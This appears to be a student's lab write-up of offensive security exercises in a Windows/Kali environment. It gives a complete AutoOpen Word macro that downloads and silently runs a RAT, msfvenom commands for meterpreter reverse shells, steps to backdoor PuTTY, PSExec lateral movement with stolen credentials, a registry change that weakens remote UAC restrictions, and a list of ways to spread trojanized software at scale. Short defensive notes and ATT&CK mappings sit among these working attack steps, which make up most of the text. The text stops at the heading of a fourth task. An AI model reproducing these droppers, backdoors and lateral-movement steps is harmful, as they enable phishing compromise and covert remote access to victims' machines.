- [[Home]]
# Task 1: Macro Creation and Delivery
* **Objective:** Create a malicious macro in Microsoft Word that downloads and executes a payload, demonstrating the technique threat actors use in phishing campaigns.
## Macro writing
* Open Word and navigate to **View > Macros > View Macros**
* Enter "AutoOpen" as the Macro Name and click Create
* In the VBA editor, delete the default content and paste the provided macro code:
```
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://YOUR_ACTUAL_IP:PORT/RAT.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If
    
    On Error GoTo ErrHandler
    
    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub
```
**NOTE:** Insert your kali IP and port on line 10  
## VIDEO DEMO: Macro code paste in VBA  
https://github.com/user-attachments/assets/02e4aca2-d721-43f0-8881-7875ba2ec90b

Generate RAT and host it:<br>
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=6666 -f exe > RAT.exe
cd ~/Desktop
python3 -m http.server 8000
```
After the connection is set up, go to your Word macro tab and click the green arrow button.
## VIDEO DEMO: Macro execution and download
https://github.com/user-attachments/assets/1aa96476-b4f8-4428-9cb2-6ad193a68e25

Set up Metasploit listener:
```
msfconsole -q

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.39
set LPORT 6666
exploit -j
```
After your listener is set up, repeat the steps for hosting the RAT. 
## VIDEO DEMO: Meterpreter session establishment

https://github.com/user-attachments/assets/f30c4a21-d52c-4305-9f33-47557a74b832

## Tech Journal Submission #1
### How does the macro achieve code execution?
* First it downloads using `MSXML2.XMLHTTP` to make an HTTP GET request to an attacker-controlled server and fetch a malicious executable in memory. Next it saves to disk using `ADODB.Stream` to write the downloaded binary to `%USERPROFILE%\Documents\launcher.exe`. It then verifies the file actually landed on disk before proceeding which makes the attack more reliable. Then it executes `WScript.Shell` to spawn `cmd /c` which runs the dropped executable. The `0` parameter hides the window so no console appears, and `False` means it doesn't wait for completion. The document returns to normal while the payload runs silently in the background.


| Step | Technique | ID |
|------|-----------|----|
Macro execution | Phishing: Spearphishing Attachment | T1566.001
Payload download | Ingress Tool Transfer | T1105
Execution via Office macro | User Execution: Malicious File | T1204.002
WScript.Shell execution | Command and Scripting Interpreter | T1059
Writing to Documents folder | Hide Artifacts | T1564

### Why is the "AutoOpen" macro name significant? 
* `AutoOpen` is a reserved VBA macro name that Microsoft Word recognizes and executes automatically when a document is opened
### What defensive measures can organizations implement to block macro-based attacks?
* Disable macros by default via Group Policy (Most effective) - Microsoft provides GPO settings to block all macros, allow only digitally signed macros, or disable macros without notification.
* Attack Surface Reduction (ASR) rules - Windows Defender ASR has specific rules that block Office applications from creating child processes, making executable content, and injecting into other processes
* Application whitelisting — Tools like Windows Defender Application Control (WDAC) or AppLocker can prevent `launcher.exe` from running from the Documents folder since that's not a standard executable location.

# Task 2: Backdoor an Executable 
* **Objective:** Add a backdoor to a legitimate Windows program that you’d use on a day-to-day basis , demonstrating how supply chain attacks and trojanized software can be used to maintain covert access.

## Download PuTTy on Windows
**Official Site:** https://www.chiark.greenend.org.uk/~sgtatham/putty/latest.html
* Save it to Desktop

## Transfer PuTTy to Kali
On Kali:
```
cd ~/Desktop
pip3 install uploadserver --break-system-packages
python3 -m uploadserver 8000
```
On Windows:
```
curl.exe -X POST http://10.0.17.39:8080/upload -F "files=@C:\Users\champuser\Desktop\putty.exe"
```
## Inject a listener with msfvenom
On Kali:
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.39 LPORT=7777 -f exe -x ~/Desktop/putty.exe -k -o ~/Desktop/putty_bd.exe
```
### Key Flags to know
`-x` - use the real putty.exe as the template<br>
`-k` - keeps the original execution untouched to not disturb operability<br>
`-o` - output the backdoored binary

## Transfer Putty 
* kill uploadserver if it is still running
On Kali:
```
cd ~/Desktop
python3 -m http.server 8000
```
On Windows:
```
curl.exe http://10.0.17.39:8000/putty_bd.exe -o putty_bd.exe
```

## Set up a Metasploit listener 
On Kali:
```
msfconsole -q

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.39
set LPORT 6666
exploit -j
```

## Execution 
on Windows:
```
.\putty_bd.exe
```
Verify that:
* PuTTy works
* Meterpreter session established

## VIDEO DEMO: Backdoor execution

https://github.com/user-attachments/assets/e9a83d13-dd46-433c-84cf-1203329f762c


### Notes
* I had an issue where I could not delete a corrupted backdoored PuTTY and ending the meterpreter session Kali did not help so I had to end the connection on the Windows side with this command:
```
Get-Process | Where-Object {$_.Path -like "*putty_bd*"} | Stop-Process -Force
```

## Tech Journal Submission #2

| Step | Technique | ID |
|------|-----------|----|
Trojanized legitimate software | Compromise Software Supply Chain | T1195.002
Binary padding/injection | Obfuscated Files: Binary Padding | T1027.001
Backdoor via legitimate software | Compromise Host Software Binary |T1554
Reverse shell callback | Non-Standard Port | T1571

### How this technique achieves persistence and evasion
* Backdoored executables achieve persistence by piggybacking on legitimate software that users install and trust. When an attacker takes a legitimate binary like PuTTY or WinSCP and injects a payload into it, it still runs like normal and executes every time it is opened. The payload may also be placed in a startup location. The payload maintains evasion because it doesn't change the binary structure of the executable, it still works as intended. It also is integrated into the core binary, not attached obviously to the end of the code. There is also the factor of known applications being less suspicious.

### Why is it difficult for antivirus software to detect backdoored executables? 
* Signature-based detection fails because the backdoored binary is structurally similar to the legitimate one.
* Heuristic detection is confused by the legitimate functionality. The program opens SSH connections, draws windows, handles user input which are all completely normal behaviors for PuTTY.

### How could an attacker distribute a backdoored executable at scale?
* Search engine optimization poisoning which manipulates search rankings so malicious download pages appear above the legitimate ones for queries like "download PuTTY Windows."
* Upload backdoored versions to third-party download sites like Softpedia, FileHippo, or similar aggregators that host mirrors of popular software.
* Send targeted emails to users of specific software with a link to a "critical security update" that delivers the backdoored binary.

### What is the risk of using unsigned or unverified software from third-party sources?
* No integrity
* No accountability 

# Task 3: Credential-Based Lateral Movement with PSExec
* **Objective:** Use stolen credentials with Metasploit's PSExec module to gain remote access to the target system and enumerate it using Meterpreter.
## Add registry key to Windows in terminal
```
REG ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\system /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```

## Set up PSExec in Metasploit
On Kali:
```
use exploit/windows/smb/psexec
set payload windows/x64/meterpreter/reverse_https
set RHOST 10.0.17.56
set SMBUSER champuser
set SMBPASS [champuser's password]
set LHOST 10.0.17.39
set LPORT 8443
show options
exploit
```
* **Note:** Port 8443 is a common HTTPS alternate port.
* Once the session is established you can run the commands

## DEMO VIDEO: Enumeration

## Enumeration Commands

### ipconfig
* **Reveals:** Output revealed the host's IPv4 address (10.0.17.56), subnet mask, default gateway (10.0.17.2), and DNS server addresses. This gives an attacker the local subnet range to calculate adjacent hosts, and the DNS server IP as a high-value lateral movement target since DNS servers typically have elevated network access.
* **MITRE ATT&CK ID:** T1016 - System Network Configuration Discovery

### sysinfo
* **Reveals:** Hostname, OS version, architecture, system language, and logged-in domain. Tells an attacker what patches/exploits might apply, whether the system is domain-joined (high value target), and the system architecture for payload generation.
* **MITRE ATT&CK ID:** T1082 - System Information Discovery

### ps
* **Reveals:** All running processes, their PIDs, architecture, user context, and full path. Tells an attacker which security tools are running (AV, EDR), which processes to migrate into for privilege escalation, and what applications are in use.
* **MITRE ATT&CK ID:** T1057 - Process Discovery

### netstat -an
* **Reveals:** All active TCP/UDP connections, listening ports, and connection states. Tells an attacker what services are running, what other systems this machine is communicating with, and potential lateral movement targets.
* **MITRE ATT&CK ID:** T1049 - System Network Connections Discovery

### net localgroup administrators 
* **Reveals:** All members of the local Administrators group. Tells an attacker which accounts have admin privileges — high value targets for credential theft or lateral movement since these credentials likely work on other machines in the environment.
* **MITRE ATT&CK ID:** T1069.001 - Permission Groups Discovery: Local Groups

### net user 
* **Reveals:** Lists all local user accounts including disabled ones and built-in accounts like Administrator and Guest. Tells an attacker which accounts exist for potential password attacks, whether the built-in Administrator account is enabled, and identifies service accounts that may have elevated privileges worth targeting.
* **MITRE ATT&CK ID:** T1087.001 - Account Discovery: Local Account

### arp -a
* **Reveals:** The ARP cache reveals recently-communicated hosts including IP addresses and MAC addresses. Requiring no active scanning, it reads the local kernel's ARP table passively, generating zero network traffic. This makes it difficult to detect via network monitoring alone. The IP addresses exposed represent hosts this machine has recently communicated with and are therefore likely reachable lateral movement targets.
* **MITRE ATT&CK ID:** T1016 - System Network Configuration Discovery

### tasklist /v
* **Reveals:** All running processes with verbose detail including username, memory usage, and window titles. Tells an attacker what security tools are running that need to be evaded, which processes run under SYSTEM or Administrator context for potential migration, and what applications and documents the user currently has open.
* **MITRE ATT&CK ID:** T1057 - Process Discovery

### getuid
* **Reveals:** The security context the Meterpreter session is running under — whether you're running as a standard user, Administrator, or SYSTEM. Critical for an attacker to know whether privilege escalation is needed before proceeding with post-exploitation.
* **MITRE ATT&CK ID:** T1033 - System Owner/User Discovery

# Task 4: RDP as Initial Access 
* **Objective:** Enable Remote Desktop Protocol on the target system and establish a graphical remote session using compromised credentials, demonstrating how attackers use RDP for hands-on-keyboard access and lateral movement.
